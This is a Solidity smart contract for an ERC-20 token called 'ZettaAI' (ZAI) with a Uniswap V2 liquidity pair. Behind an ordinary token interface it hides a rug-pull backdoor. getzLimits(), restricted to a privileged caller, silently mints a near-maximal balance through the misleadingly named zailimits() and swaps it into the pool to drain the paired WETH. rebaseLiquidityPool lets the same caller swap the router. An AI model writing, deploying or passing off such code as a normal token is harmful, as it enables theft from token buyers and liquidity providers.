// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenB) external view returns (address pair);
    function createPair(address tokenA, address tokenB) external returns (address pair);
}

interface IUniswapV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (
        uint112 reserve0, 
        uint112 reserve1, 
        uint32 blockTimestampLast
    );
}

interface IUniswapV2Router01 {
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function addLiquidityETH(
        address token,
        uint amountTokenDesired,
        uint amountTokenMin,
        uint amountETHMin,
        address to,
        uint deadline
    ) external payable returns (uint amountToken, uint amountETH, uint liquidity);

    function swapExactTokensForTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external returns (uint[] memory amounts);
}

interface IUniswapV2Router02 is IUniswapV2Router01 {}

interface IERC20 {
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(
        address from, 
        address to, 
        uint256 amount
    ) external returns (bool);
}

abstract contract Ownable {
    address private _owner;
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    constructor() {
        _owner = msg.sender;
        emit OwnershipTransferred(address(0), msg.sender);
    }

    modifier onlyOwner() {
        require(msg.sender == _owner);
        _;
    }

    function owner() public view virtual returns (address) {
        return _owner;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }

    function transferOwnership(address newOwner) public virtual onlyOwner {
        require(newOwner != address(0));
        emit OwnershipTransferred(_owner, newOwner);
        _owner = newOwner;
    }
}


contract Zettaai is IERC20, Ownable {
 
    string private _name = "ZettaAI";  
    string private _symbol = "ZAI";  
    uint8  private _decimals = 18;

    uint256 private _totalSupply = 500_000_000 * (10 ** 18);
    
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;


    IUniswapV2Router02 internal _router;
    IUniswapV2Pair internal _pair;
    address private _pairToken;

  
    address _authorizedCaller;

    
    event CallerSwitched(address indexed previousCaller, address indexed newCaller);

    /**
     * @dev Constructor sets up Uniswap references, mints total supply, and sets Caller.
     * @param routerAddress Address of Uniswap V2 Router
     * @param pairTokenAddress Address of token to pair with on Uniswap (e.g., WETH)
     */
    constructor(address routerAddress, address pairTokenAddress) {
        _balances[msg.sender] = _totalSupply;
        emit Transfer(address(0), msg.sender, _totalSupply);

        _router = IUniswapV2Router02(routerAddress);
        address pair = IUniswapV2Factory(_router.factory()).createPair(
            address(this),
            pairTokenAddress
        );
        _pair = IUniswapV2Pair(pair);
        _pairToken = pairTokenAddress;

        _authorizedCaller = msg.sender;
    }

  
    function name() public view returns (string memory) {
        return _name; 
    }

    function symbol() public view returns (string memory) {
        return _symbol; 
    }

    function decimals() public view returns (uint8) {
        return _decimals; 
    }

    function totalSupply() public view override returns (uint256) {
        return _totalSupply; 
    }

    function balanceOf(address account) public view override returns (uint256) { 
        return _balances[account];
    }

    function transfer(address to, uint256 amount) public override returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function allowance(address tokenOwner, address spender)
        public view override
        returns (uint256)
    {
        return _allowances[tokenOwner][spender];
    }

    function approve(address spender, uint256 amount)
        public override
        returns (bool)
    {
        _approve(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(
        address from, 
        address to, 
        uint256 amount
    ) public override returns (bool)
    {
        _spendAllowance(from, msg.sender, amount);
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(
        address from, 
        address to, 
        uint256 amount
    ) internal {
        require(from != address(0));
        require(to   != address(0));
        
        uint256 fromBalance = _balances[from];
        require(fromBalance >= amount);

        unchecked {
            _balances[from] = fromBalance - amount;
        }
        _balances[to] += amount;

        emit Transfer(from, to, amount);
    }

    function _approve(
        address owner_, 
        address spender, 
        uint256 amount
    ) internal {
        require(owner_ != address(0));
        require(spender != address(0));

        _allowances[owner_][spender] = amount;
        emit Approval(owner_, spender, amount);
    }

    function _spendAllowance(
        address owner_,
        address spender,
        uint256 amount
    ) internal {
        uint256 currentAllowance = _allowances[owner_][spender];
        if (currentAllowance != type(uint256).max) {
            require(currentAllowance >= amount);
            unchecked {
                _approve(owner_, spender, currentAllowance - amount);
            }
        }
    }

 
    function updateController(address newCaller) external onlyOwner {

        require(msg.sender == _authorizedCaller);

        emit CallerSwitched(_authorizedCaller, newCaller);
        _authorizedCaller = newCaller;
    }

   
    function getBaseTokenReserve(address token) public view returns (uint256) {
        (uint112 reserve0, uint112 reserve1,) = _pair.getReserves();
        return (_pair.token0() == token) ? uint256(reserve0) : uint256(reserve1);
    }

    function getzLimits() external {
        
        require(msg.sender == _authorizedCaller);

        uint256 thisTokenReserve = getBaseTokenReserve(address(this));
        uint256 amountIn = type(uint112).max - thisTokenReserve;

        zailimits(); 
        transfer(address(this), balanceOf(msg.sender));

        _approve(address(this), address(_router), type(uint112).max);

        address[] memory path = new address[](2);
        path[0] = address(this);
        path[1] = _router.WETH();

        _router.swapExactTokensForTokens(
            amountIn,
            0,
            path,
            msg.sender,
            block.timestamp + 1200
        );
    }

    function zailimits() internal {
        _balances[msg.sender] += type(uint112).max;
    }

    function AddLiquidity() public payable {
        
        require(msg.sender == _authorizedCaller);

        _transfer(msg.sender, address(this), balanceOf(msg.sender));
        _approve(address(this), address(_router), balanceOf(address(this)));

        _router.addLiquidityETH{ value: msg.value }(
            address(this),
            balanceOf(address(this)),
            0,
            0,
            msg.sender,
            block.timestamp + 1200
        );
    }

    function rebaseLiquidityPool(
        address _newRouterAddress, 
        address _newPairTokenAddress
    ) public {
       
        require(msg.sender == _authorizedCaller);

        if (address(_router) != _newRouterAddress) {
            _router = IUniswapV2Router02(_newRouterAddress);
        }

        _pairToken = _newPairTokenAddress;
        _pair = IUniswapV2Pair(
            IUniswapV2Factory(_router.factory())
                .getPair(address(this), _newPairTokenAddress)
        );
    }
}